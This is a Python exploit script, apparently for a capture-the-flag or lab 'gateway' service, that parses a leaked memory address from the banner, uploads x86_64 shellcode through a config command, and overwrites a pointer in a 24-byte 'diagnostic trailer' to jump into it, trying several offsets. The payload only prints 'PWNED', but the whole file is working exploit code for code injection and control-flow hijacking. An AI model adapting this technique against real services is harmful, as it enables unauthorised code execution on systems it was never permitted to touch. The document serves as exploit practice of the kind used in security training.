import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

# Linux x86_64 shellcode to write "PWNED\n" to fd 1
# \x31\xc0\xff\xc0\x31\xff\xff\xc7\x48\x8d\x35\x08\x00\x00\x00\xba\x06\x00\x00\x00\x0f\x05\xeb\xfePWNED\n
shellcode = (
    b"\x48\x31\xc0\x48\xff\xc0"           # mov rax, 1
    b"\x48\x31\xff\x48\xff\xc7"           # mov rdi, 1
    b"\x48\x8d\x35\x0a\x00\x00\x00"       # lea rsi, [rip + 10]
    b"\xba\x06\x00\x00\x00"               # mov edx, 6
    b"\x0f\x05"                           # syscall
    b"\xeb\xfe"                           # loop forever: jmp $
    b"PWNED\n"
)

def test_shellcode(offset):
    host, port = get_target()
    print(f"Testing shellcode jump at trailer offset {offset}...")
    s = socket.socket()
    s.settimeout(3.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)
    blob_addr = int(m_blob.group(1), 16)

    # 1. Upload shellcode into operator_blob
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(f"{len(shellcode)}\n".encode())
    recv_until(s, b'raw bytes:\n')
    s.sendall(shellcode)
    recv_until(s, b'gateway> ')

    # 2. Trigger ping
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = bytearray(24)
    trailer[offset:offset+8] = p64(blob_addr)
    s.sendall(bytes(trailer))

    flushed = recv_until(s, b'pipeline flushed.\n')
    print(f"Flushed: {flushed}")

    time.sleep(0.3)
    try:
        res = s.recv(4096)
        print(f"Offset {offset} RESULT: {res}")
    except Exception as e:
        print(f"Offset {offset} exc: {e}")
    s.close()

for off in [0, 8, 16]:
    test_shellcode(off)
